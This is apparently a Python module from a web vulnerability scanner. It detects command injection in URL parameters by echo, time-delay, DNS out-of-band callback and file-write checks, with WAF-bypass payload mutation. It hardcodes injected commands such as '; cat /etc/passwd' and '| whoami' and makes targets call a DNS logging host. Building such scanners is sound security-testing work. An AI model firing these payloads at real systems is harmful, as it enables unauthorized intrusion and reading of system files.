"""
Sentinel-X 命令执行检测引擎（v4）
支持场景：
- 回显检测（Linux/Windows 两套 payload）
- 时间盲注（基线对比 + 复现确认，慢目标跳过）
- DNS 外带（dnslog.cn 或自定义 API）
- 写文件验证（Linux/Windows 路径）
- WAF 绕过（payload 库内置 + 变形器）
接入 payload 库，按平台与检测方式分类加载
"""

import asyncio
import difflib
import os
import random
import re
import string
import time
import urllib.parse
import uuid
from typing import Any, Dict, List, Optional, Tuple

import aiohttp

from core.payload_transformer import PayloadLibrary, PayloadTransformer
from core.vuln_engine.base_engine import BaseVulnEngine
from utils.logger import get_logger

logger = get_logger(__name__)

# 慢目标基线阈值（秒），超过则跳过时间盲注
SLOW_TARGET_BASELINE = 2.0


class CommandExecutionEngine(BaseVulnEngine):
    """命令执行检测引擎"""

    def __init__(self):
        super().__init__()
        self.vuln_name = "命令执行"
        self.level = "严重"
        self.transformer = PayloadTransformer()

        # 从 payload 库加载全部命令执行 payload
        self.payload_lib = PayloadLibrary.load("command_execution")
        all_payloads = self.payload_lib.get("payloads", [])

        # 按检测方式分组
        self.echo_payloads: List[Tuple[str, str]] = []      # (payload, platform)
        self.time_payloads: List[Tuple[str, float, str]] = []  # (payload, delay, platform)
        self.dns_payloads: List[Tuple[str, str]] = []       # (payload_template, platform)
        self.write_payloads: List[Tuple[str, str]] = []     # (payload_template, platform)
        self.waf_bypass_payloads: List[Tuple[str, str]] = []  # (payload, platform)

        for item in all_payloads:
            ptype = item.get("type", "")
            payload = item.get("payload", "")
            platform = item.get("platform", "unknown")
            if ptype == "echo":
                self.echo_payloads.append((payload, platform))
            elif ptype == "time_based":
                delay = self._extract_delay(payload)
                self.time_payloads.append((payload, delay, platform))
            elif ptype == "dns_exfil":
                self.dns_payloads.append((payload, platform))
            elif ptype == "write_file":
                self.write_payloads.append((payload, platform))
            elif ptype == "waf_bypass":
                self.waf_bypass_payloads.append((payload, platform))

        # 回显特征（Linux + Windows）
        self.echo_patterns = [
            r"uid=\d+\([^)]*\)",
            r"gid=\d+\([^)]*\)",
            r"groups=\d+",
            r"root:.*:0:0:",
            r"\[fonts\]",
            r"\[extensions\]",
            r"Windows IP Configuration",
            r"Ethernet adapter",
            r"Windows \[Version",
            r"daemon:.*:1:1:",
            r"bin:.*:2:2:",
            r"sys:.*:3:3:",
            r"sync:.*:4:4:",
            r"games:.*:5:5:",
            r"man:.*:6:6:",
            r"lp:.*:7:7:",
            r"mail:.*:8:8:",
            r"news:.*:9:9:",
            r"uucp:.*:10:10:",
        ]

    def _extract_delay(self, payload: str) -> float:
        """从 time_based payload 中提取延迟秒数（正则取第一个数字，若失败则默认 5 秒）"""
        m = re.search(r"(\d+(?:\.\d+)?)", payload)
        if m:
            try:
                delay = float(m.group(1))
                if delay <= 0:
                    return 5.0
                return delay
            except ValueError:
                pass
        return 5.0

    async def scan(self, target: str, options: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
        """
        执行命令执行扫描
        options 扩展参数：
          - CMD_DNSLOG_DOMAIN: DNS 回弹域名
          - CMD_DNSLOG_API_KEY: API Key（可选）
          - CMD_DNSLOG_API_URL: 查询 API 地址
          - CMD_ECHO_SCAN: 是否进行回显检测（默认 True）
          - CMD_TIME_SCAN: 是否进行时间盲注（默认 True）
          - CMD_DNS_SCAN: 是否进行 DNS 外带（默认 True，需配置）
          - CMD_WRITE_SCAN: 是否进行写文件验证（默认 True）
          - WAF_BYPASS: 是否启用变形绕过（默认 True）
        """
        options = options or {}
        timeout = options.get("timeout", 10)
        verify_ssl = options.get("verify_ssl", False)
        follow_redirects = options.get("follow_redirects", True)
        user_agent = options.get("user_agent", "Mozilla/5.0")

        params = self._extract_params(target)
        if not params:
            return self.build_result(target, None, 0, detail="未发现可测试参数")

        headers = {"User-Agent": user_agent, "Accept": "*/*"}
        if options.get("cookies"):
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in options["cookies"].items())
        if options.get("headers"):
            headers.update(options["headers"])

        timeout_obj = aiohttp.ClientTimeout(total=timeout)
        connector = aiohttp.TCPConnector(ssl=verify_ssl)

        async with self.session_scope(options, timeout_obj=timeout_obj, connector=connector, headers=headers) as session:
            # 获取基线响应（用于回显和写文件对比）
            baseline_text, baseline_status = await self._fetch(session, target, follow_redirects)
            baseline_norm = self._norm_text(baseline_text or "")

            for param, value in params.items():
                # 1. 回显检测（含 WAF 绕过）
                if options.get("CMD_ECHO_SCAN", True):
                    result = await self._test_echo(session, target, param, value,
                                                   baseline_text, baseline_status, baseline_norm,
                                                   follow_redirects, options)
                    if result:
                        return result

                # 2. 时间盲注检测
                if options.get("CMD_TIME_SCAN", True):
                    result = await self._test_time_based(session, target, param, value,
                                                         follow_redirects)
                    if result:
                        return result

                # 3. DNS 外带检测
                if options.get("CMD_DNS_SCAN", True):
                    result = await self._test_dns_exfil(session, target, param, value,
                                                        follow_redirects, options)
                    if result:
                        return result

                # 4. 写文件验证
                if options.get("CMD_WRITE_SCAN", True):
                    result = await self._test_write_file(session, target, param, value,
                                                         follow_redirects, baseline_text)
                    if result:
                        return result

        return self.build_result(target, None, 0, detail="未发现命令执行")

    # ------------------------------------------------------------------
    # 回显检测（含 WAF 绕过）
    # ------------------------------------------------------------------
    async def _test_echo(self, session, target, param, value, baseline_text, baseline_status,
                         baseline_norm, follow_redirects, options):
        """回显检测：使用 payload 库 echo + waf_bypass + 变形器绕过"""
        payload_candidates: List[Tuple[str, str]] = []

        # 1. 普通 echo payload
        payload_candidates.extend(self.echo_payloads)

        # 2. WAF bypass payload（库内）
        payload_candidates.extend(self.waf_bypass_payloads)

        # 3. 对核心 payload 应用变形器生成额外绕过变体
        if options.get("WAF_BYPASS", True):
            core_payloads = ["; id", "| whoami", "; cat /etc/passwd", "; ipconfig", "| type C:\\Windows\\win.ini"]
            for cp in core_payloads:
                for variant in self.transformer.generate_variants(cp, max_variants=3,
                                                                  transformers=["url_encode", "double_url",
                                                                                "case_confuse", "space_replace",
                                                                                "comment_insert"]):
                    payload_candidates.append((variant, "unknown"))

        # 去重（保留顺序）
        seen = set()
        unique_candidates = []
        for p, plat in payload_candidates:
            if p not in seen:
                seen.add(p)
                unique_candidates.append((p, plat))

        # 限制回显 payload 数量，避免请求过多（最多 100 个）
        if len(unique_candidates) > 100:
            unique_candidates = random.sample(unique_candidates, 100)

        for payload, platform in unique_candidates:
            test_url = self._replace_param_raw(target, param, value + payload)
            resp_text, status = await self._fetch(session, test_url, follow_redirects)
            if resp_text is None:
                continue

            # 检查响应中是否出现新特征（且基线中不存在）
            for pattern in self.echo_patterns:
                if re.search(pattern, resp_text, re.IGNORECASE):
                    # 基线中已存在该特征，不作为证据
                    if baseline_text and re.search(pattern, baseline_text, re.IGNORECASE):
                        continue
                    evidence = {
                        "type": "echo",
                        "param": param,
                        "payload": payload,
                        "platform": platform,
                        "status_code": status,
                        "response_snippet": resp_text[:500],
                    }
                    return self.build_result(target, evidence, 0.9, detail="命令执行回显")
        return None

    # ------------------------------------------------------------------
    # 时间盲注检测
    # ------------------------------------------------------------------
    async def _test_time_based(self, session, target, param, value, follow_redirects):
        """时间盲注：基线对照 + 显著偏离 + 两次复现确认，慢目标跳过"""
        baseline = await self._measure_baseline(session, self._replace_param(target, param, value), follow_redirects)
        if baseline is None:
            return None
        if baseline >= SLOW_TARGET_BASELINE:
            logger.info(f"目标基线耗时 {baseline:.2f}s 过高，跳过命令执行时间盲注: {target}")
            return None

        for payload, delay, platform in self.time_payloads:
            test_url = self._replace_param_raw(target, param, value + payload)

            # 首测：必须完整返回，且显著高于基线
            t1 = await self._timed_request(session, test_url, follow_redirects)
            if t1 is None or t1 < delay - 0.5 or t1 < baseline + delay * 0.6:
                continue

            # 复测 2 次：真实注入每次都稳定延迟
            confirmed = True
            elapsed_list = [t1]
            for _ in range(2):
                t2 = await self._timed_request(session, test_url, follow_redirects)
                if t2 is None or t2 < delay - 0.5:
                    confirmed = False
                    break
                elapsed_list.append(t2)

            if confirmed:
                evidence = {
                    "type": "time_based",
                    "param": param,
                    "payload": payload,
                    "platform": platform,
                    "delay_seconds": delay,
                    "baseline_seconds": round(baseline, 2),
                    "elapsed_seconds": [round(e, 2) for e in elapsed_list],
                }
                return self.build_result(target, evidence, 0.85,
                                         detail=f"命令执行时间盲注（3次稳定延迟{delay}s）")
        return None

    # ------------------------------------------------------------------
    # DNS 外带检测
    # ------------------------------------------------------------------
    async def _test_dns_exfil(self, session, target, param, value, follow_redirects, options):
        """DNS 外带：构造 payload 让目标执行 ping/nslookup 等发起 DNS 查询，轮询平台确认"""
        domain = options.get("CMD_DNSLOG_DOMAIN") or os.getenv("CMD_DNSLOG_DOMAIN")
        if not domain:
            return None

        api_url = options.get("CMD_DNSLOG_API_URL") or os.getenv("CMD_DNSLOG_API_URL", "http://dnslog.cn/api/getrecords")
        api_key = options.get("CMD_DNSLOG_API_KEY") or os.getenv("CMD_DNSLOG_API_KEY", "")

        token = uuid.uuid4().hex[:12]
        callback_host = f"{token}.{domain}"

        for template, platform in self.dns_payloads:
            # 替换 <callback> 占位符
            if "<callback>" not in template:
                continue
            payload = template.replace("<callback>", callback_host)
            test_url = self._replace_param_raw(target, param, value + payload)
            try:
                async with session.get(test_url, allow_redirects=follow_redirects) as resp:
                    await resp.read()
            except Exception:
                continue

            # 轮询 API 确认回弹
            for _ in range(options.get("dns_poll_count", 8)):
                await asyncio.sleep(options.get("dns_poll_interval", 1.0))
                try:
                    params = {"token": token}
                    if api_key:
                        params["apikey"] = api_key
                    async with session.get(api_url, params=params) as resp:
                        data = await resp.json(content_type=None)
                    records = data if isinstance(data, list) else data.get("records", [])
                    hits = [r for r in records if token in str(r)]
                    if hits:
                        evidence = {
                            "type": "dns_exfil",
                            "param": param,
                            "payload": payload,
                            "platform": platform,
                            "dnslog_domain": domain,
                            "token": token,
                            "callbacks": str(hits)[:500],
                        }
                        return self.build_result(target, evidence, 0.9,
                                                 detail=f"DNS外带确认（{len(hits)} 次解析）")
                except Exception as e:
                    logger.debug(f"DNS API 查询失败: {e}")
                    break
        return None

    # ------------------------------------------------------------------
    # 写文件验证
    # ------------------------------------------------------------------
    async def _test_write_file(self, session, target, param, value, follow_redirects, baseline_text):
        """写文件验证：写入随机文件并读取回显 pwned_<marker>"""
        marker = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))

        for template, platform in self.write_payloads:
            if "<marker>" not in template:
                continue
            payload = template.replace("<marker>", marker)
            test_url = self._replace_param_raw(target, param, value + payload)
            resp_text, status = await self._fetch(session, test_url, follow_redirects)
            if resp_text and f"pwned_{marker}" in resp_text:
                # 基线中不应存在该标记
                if baseline_text and f"pwned_{marker}" in baseline_text:
                    continue
                evidence = {
                    "type": "write_file",
                    "param": param,
                    "payload": payload,
                    "platform": platform,
                    "status_code": status,
                    "marker": marker,
                    "response_snippet": resp_text[:500],
                }
                return self.build_result(target, evidence, 0.95, detail="命令执行写文件验证成功")
        return None

    # ------------------------------------------------------------------
    # 公共测量工具
    # ------------------------------------------------------------------
    async def _timed_request(self, session, url: str, follow_redirects: bool) -> Optional[float]:
        """发起请求并返回耗时；请求失败/超时返回 None"""
        start = time.time()
        text, _ = await self._fetch(session, url, follow_redirects)
        elapsed = time.time() - start
        return elapsed if text is not None else None

    async def _measure_baseline(self, session, url: str, follow_redirects: bool) -> Optional[float]:
        """测量目标基线响应耗时（取多次中最快一次）"""
        times = []
        for _ in range(2):
            t = await self._timed_request(session, url, follow_redirects)
            if t is not None:
                times.append(t)
        return min(times) if times else None

    @staticmethod
    def _norm_text(text: str) -> str:
        """压缩空白，用于相似度比较（当前引擎未使用，保留备用）"""
        return re.sub(r"\s+", " ", text or "")[:20000]

    # ------------------------------------------------------------------
    # 底层工具
    # ------------------------------------------------------------------
    async def _fetch(self, session, url, follow_redirects):
        try:
            async with session.get(url, allow_redirects=follow_redirects) as resp:
                return await resp.text(errors='ignore'), resp.status
        except Exception:
            return None, 0

    def _extract_params(self, url):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        return {k: v[0] if isinstance(v, list) else v for k, v in params.items()}

    def _replace_param(self, url, param, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        params[param] = [value]
        new_query = urllib.parse.urlencode(params, doseq=True)
        return urllib.parse.urlunparse(parsed._replace(query=new_query))

    def _replace_param_raw(self, url, param, value):
        """替换参数值，但保留特殊字符原样（用于已编码或包含特殊语法的 payload）"""
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        new_params = []
        for k, v in params:
            if k == param:
                new_params.append((k, value))
            else:
                new_params.append((k, v))
        new_query = "&".join(f"{k}={v}" for k, v in new_params)
        return urllib.parse.urlunparse(parsed._replace(query=new_query))